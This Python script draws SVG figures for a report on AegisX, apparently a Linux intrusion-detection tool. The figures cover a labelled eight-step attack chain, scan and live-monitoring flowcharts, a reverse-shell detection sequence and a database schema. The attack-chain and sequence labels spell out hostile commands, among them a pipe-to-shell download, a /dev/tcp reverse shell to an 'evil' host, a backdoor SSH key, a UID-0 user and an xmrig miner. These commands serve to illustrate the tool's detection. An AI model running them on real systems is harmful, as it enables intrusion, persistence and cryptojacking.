import os
import sys
sys.path.insert(0, "/home/nguyenloc/Documents/DuanCode/AegisX/docs/report-assets")
from svgkit import SVG, PALETTE as P  # noqa: E402

OUT = "/home/nguyenloc/Documents/DuanCode/AegisX/docs/report-assets/svg"
os.makedirs(OUT, exist_ok=True)


# ---------- H6: Chuỗi tấn công & thời điểm phát hiện ----------
def h6():
    rows = [
        ("0", "curl … | sh  (tải payload)", "DOWNLOAD_PIPE_SHELL · 75", False),
        ("1", "bash -i >& /dev/tcp/evil/4444", "BASH_SOCKET_SHELL · 90 → Incident", False),
        ("2", "unset HISTFILE", "SHELL_HISTORY_DISABLE · 35", False),
        ("3", "setenforce 0 ; ufw disable", "SELINUX / FIREWALL · 85 / 60", False),
        ("4", "echo KEY >> authorized_keys", "SSH_AUTHORIZED_KEYS · 85", False),
        ("5", "useradd -o -u 0 svc", "ROOT_USER_ADD · 85", False),
        ("6", "chattr +i /tmp/.x/xmrig", "FILE_IMMUTABLE_SET · 50", False),
        ("7", "xmrig -o stratum+tcp://…  (MỤC TIÊU)", "STRATUM_MINER · 60", True),
    ]
    s = SVG(1120, 560)
    s.text(300, 36, "Kẻ tấn công (chuỗi 8 bước)", 15, P["accent"], bold=True)
    s.text(840, 36, "AegisX phát hiện", 15, P["accent"], bold=True)
    y0, rh = 62, 58
    for i, (n, act, det, goal) in enumerate(rows):
        y = y0 + i * rh
        s.rect(40, y, 40, 42, P["accent"] if not goal else P["red_s"], P["accent"], rx=6, sw=0)
        s.text(60, y + 21, n, 15, "#FFFFFF", bold=True)
        s.box(95, y, 420, 42, [act], P["red_f"] if goal else "#FFFFFF",
              P["red_s"] if goal else P["gray_s"], 13.5, bold_first=False, rx=6)
        s.line(515, y + 21, 600, y + 21)
        s.box(600, y, 480, 42, [det], P["blue_f"], P["blue_s"], 13.5, bold_first=False, rx=6)
    s.text(560, 540,
           "Phát hiện ngay từ BƯỚC 0; mục tiêu (đào tiền) mãi bước 7 — mỗi dòng là một cơ hội cắt chuỗi",
           12.5, P["muted"], italic=True)
    s.save(f"{OUT}/h6_killchain.svg")


# ---------- flowchart helpers ----------
def term(s, cx, y, text, w=180, h=44):
    s.rect(cx - w / 2, y, w, h, P["gray_f"], P["gray_s"], rx=22, sw=1.6)
    s.text(cx, y + h / 2, text, 13.5, P["ink"])


def proc(s, cx, y, lines, w=240, h=52, fill="#FFFFFF", stroke=None):
    s.box(cx - w / 2, y, w, h, lines if isinstance(lines, list) else [lines],
          fill, stroke or P["blue_s"], 13.5, bold_first=False, rx=6)


def dec(s, cx, y, text, w=180, h=70):
    pts = f"{cx},{y} {cx+w/2},{y+h/2} {cx},{y+h} {cx-w/2},{y+h/2}"
    s.parts.append(f'<polygon points="{pts}" fill="{P["yellow_f"]}" '
                   f'stroke="{P["yellow_s"]}" stroke-width="1.6"/>')
    s.text(cx, y + h / 2, text, 12.5, P["ink"])


# ---------- H7: Hoạt động aegisx live ----------
def h7():
    s = SVG(760, 760)
    cx = 300
    term(s, cx, 20, "Bắt đầu")
    proc(s, cx, 90, "Quét /proc (vòng lặp)")
    dec(s, cx, 175, "Tiến trình MỚI?", 170, 66)
    proc(s, cx, 285, ["Dựng Event argv", "(process.command_line_observed)"], 270)
    proc(s, cx, 370, "engine.evaluate(event)", 250, fill=P["orange_f"], stroke=P["orange_s"])
    dec(s, cx, 455, "Có phát hiện?", 170, 66)
    proc(s, cx, 565, ["In cảnh báo + notify", "nạp vào bộ tương quan"], 260,
         fill=P["blue_f"])
    dec(s, cx, 650, "≥ 2 giai đoạn cùng dòng dõi?", 230, 70)
    proc(s, 648, 655, ["⚑ ATTACK", "SEQUENCE"], 176, 56, fill=P["red_f"], stroke=P["red_s"])
    # arrows
    s.line(cx, 64, cx, 90)
    s.line(cx, 142, cx, 175)
    s.line(cx, 241, cx, 285)
    s.lbl(cx + 24, 263, "có")
    s.line(cx, 337, cx, 370)
    s.line(cx, 422, cx, 455)
    s.line(cx, 521, cx, 565)
    s.lbl(cx + 24, 543, "có")
    s.line(cx, 617, cx, 650)
    s.line(cx + 115, 685, 556, 683)
    s.lbl(500, 668, "có")
    # loop backs
    s.path(f"M{cx-85},208 H120 V112 H{cx-120}", arrow=True)
    s.lbl(120, 160, "không")
    s.path(f"M{cx-85},488 H90 V112 H{cx-120}", arrow=True)
    s.lbl(90, 300, "không")
    s.save(f"{OUT}/h7_live.svg")


# ---------- H8: Hoạt động aegisx scan ----------
def h8():
    s = SVG(900, 660)
    cx = 450
    term(s, cx, 20, "Đọc byte của tệp (không thực thi)")
    proc(s, cx, 90, "Xác định loại tệp (magic) + SHA-256", 320, fill=P["gray_f"],
         stroke=P["gray_s"])
    s.line(cx, 64, cx, 90)
    s.line(cx, 142, cx, 185)
    # three parallel lanes
    lanes = [
        (170, ["Lớp 1 — ENGINE", "chạy 28 luật trên", "nội dung tệp/chuỗi"], P["orange_f"],
         P["orange_s"]),
        (450, ["Lớp 2 — TĨNH", "entropy (đóng gói),", "chuỗi khả nghi"], P["blue_f"],
         P["blue_s"]),
        (730, ["Lớp 3 — NỘI DUNG ẨN", "polyglot, SVG/PDF/macro,", ".desktop + lộ nội dung"],
         P["purple_f"], P["purple_s"]),
    ]
    for lx, lines, f, st in lanes:
        s.box(lx - 130, 185, 260, 80, lines, f, st, 13, rx=8)
        s.elbow(cx, 184, lx, 185, arrow=True)
    proc(s, cx, 330, ["Tổng hợp điểm + severity (thang 0–100)"], 360, fill=P["orange_f"],
         stroke=P["orange_s"])
    for lx, *_ in lanes:
        s.elbow(lx, 265, cx, 330, arrow=True)
    proc(s, cx, 420, ["Báo cáo: điểm · rule khớp · nội dung lộ", "(--notify: popup + log)"], 420,
         fill=P["blue_f"])
    s.line(cx, 382, cx, 420)
    term(s, cx, 510, "Mã thoát theo severity (0/2/3/4)", 320)
    s.line(cx, 472, cx, 510)
    s.text(cx, 585, "Chỉ ĐỌC byte — không thực thi, không nạp, không chạy tệp",
           13, P["muted"], italic=True)
    s.save(f"{OUT}/h8_scan.svg")


# ---------- H9: Tuần tự phát hiện reverse shell ----------
def h9():
    s = SVG(1060, 560)
    parts = [("Tiến trình", 110), ("eBPF (nhân)", 320), ("Agent /proc", 520),
             ("Detection Engine", 740), ("Incident / CLI", 950)]
    for name, x in parts:
        s.box(x - 90, 30, 180, 44, [name], P["blue_f"], P["blue_s"], 13)
        s.line(x, 74, x, 500, P["gray_s"], 1.4, dash="5 5", arrow=False)

    def msg(y, x1, x2, text, dashed=False):
        s.line(x1, y, x2, y, P["line"], 1.8, dash="5 4" if dashed else None, arrow=True)
        midx = (x1 + x2) / 2
        s.text(midx, y - 11, text, 12.5, P["ink"])

    s.text(110, 95, "exec  bash -i >& /dev/tcp/…", 12.5, P["ink"])
    s.path("M135,104 C 175,124 175,124 135,144", arrow=True)
    msg(175, 110, 320, "sinh tiến trình")
    msg(215, 320, 740, "process.started — danh tính (KHÔNG argv) [thời gian thực]", False)
    msg(275, 110, 520, "ảnh chụp /proc [~giây]")
    msg(315, 520, 740, "process.command_line_observed — argv đầy đủ", True)
    # self message evaluate
    s.text(740, 360, "evaluate → BASH_SOCKET_SHELL_V1 (90)", 12.5, P["ink"])
    s.path("M770,370 C 815,388 815,388 770,406", arrow=True)
    msg(440, 740, 950, "score ≥ 80 → Incident OPEN / UNDETERMINED", False)
    msg(480, 950, 950, "cảnh báo (notify / CLI)", True)
    s.path("M980,462 C 1010,468 1010,492 965,478", arrow=True)
    s.save(f"{OUT}/h9_tuantu.svg")


# ---------- H10: ERD ----------
def entity(s, x, y, w, name, rows):
    rh = 20
    h = 28 + rh * len(rows) + 6
    s.rect(x, y, w, h, "#FFFFFF", P["purple_s"], rx=4, sw=1.6)
    s.rect(x, y, w, 28, P["purple_f"], P["purple_s"], rx=4, sw=1.6)
    s.text(x + w / 2, y + 14, name, 13.5, P["purple_s"], bold=True)
    s.line(x, y + 28, x + w, y + 28, P["purple_s"], 1.2, arrow=False)
    for i, (k, col) in enumerate(rows):
        s.text(x + 10, y + 42 + i * rh, k, 11.8,
               P["accent"] if col else P["ink"], anchor="start", bold=col)
    return (x, y, w, h)


def h10():
    s = SVG(1180, 660)
    dev = entity(s, 460, 30, 260, "devices",
                 [("id  (PK)", True), ("external_id · name", False),
                  ("os · os_version · kernel", False), ("architecture · token_digest", False)])
    ev = entity(s, 60, 230, 300, "events",
                [("id  (PK)", True), ("device_id  (FK→devices)", True),
                 ("event_type · source · timestamp", False),
                 ("process_id · parent_process_id", False),
                 ("process_boot_id · start_time_ns", False),
                 ("executable · data (JSON)", False)])
    det = entity(s, 460, 300, 280, "detections",
                 [("id  (PK)", True), ("device_id  (FK)", True),
                  ("source_event_id  (FK→events)", True),
                  ("rule_id · severity", False),
                  ("score_contribution · reason", False),
                  ("evidence_event_ids (JSON)", False)])
    inc = entity(s, 840, 40, 300, "incidents",
                 [("id  (PK) · incident_key", True), ("device_id  (FK)", True),
                  ("status · disposition", False), ("severity · risk_score", False),
                  ("confidence · policy_id/ver", False), ("first/last_evidence_at", False)])
    cand = entity(s, 840, 320, 300, "correlation_candidates",
                  [("id  (PK) · correlation_key", True), ("device_id  (FK)", True),
                   ("strategy_id · confidence", False), ("aggregate_score", False),
                   ("start/end_timestamp", False)])

    def rel(a, b, lab, one="1", many="N"):
        (ax, ay, aw, ah) = a
        (bx, by, bw, bh) = b
        x1, y1 = ax + aw / 2, ay + ah
        x2, y2 = bx + bw / 2, by
        s.line(x1, y1, x2, y2, P["gray_s"], 1.6, arrow=False)
        s.text(x1 + 8, y1 + 12, one, 12, P["muted"], anchor="start")
        s.text(x2 + 8, y2 - 10, many, 12, P["muted"], anchor="start")

    # devices 1—N to events/detections/incidents/candidates
    s.line(460 + 130, 30 + 106, 60 + 150, 230, P["gray_s"], 1.6, arrow=False)
    s.text(300, 210, "1 — N", 12, P["muted"])
    s.line(600, 136, 600, 300, P["gray_s"], 1.6, arrow=False)
    s.text(612, 220, "1 — N", 12, P["muted"], anchor="start")
    s.line(720, 70, 840, 90, P["gray_s"], 1.6, arrow=False)
    s.text(770, 66, "1 — N", 12, P["muted"])
    s.line(720, 110, 840, 360, P["gray_s"], 1.6, arrow=False)
    s.text(800, 250, "1 — N", 12, P["muted"])
    # events 1—N detections (source_event)
    s.line(360, 330, 460, 360, P["gray_s"], 1.6, arrow=False)
    s.text(400, 330, "1 — N", 12, P["muted"])
    # incidents N—N detections/events, candidates (association tables)
    s.line(840, 150, 740, 360, P["gray_s"], 1.4, dash="4 4", arrow=False)
    s.text(815, 270, "N — N", 12, P["muted"])
    s.line(990, 470, 990, 320, P["gray_s"], 1.4, dash="4 4", arrow=False)
    s.text(1000, 300, "gộp", 12, P["muted"], anchor="start")
    s.text(590, 630,
           "Lược đồ quan hệ chuẩn hóa (PostgreSQL). Các bảng kết hợp incident↔detections/events "
           "biểu diễn quan hệ N—N.", 12.5, P["muted"], italic=True)
    s.save(f"{OUT}/h10_erd.svg")


for fn in (h6, h7, h8, h9, h10):
    fn()
print("done B")
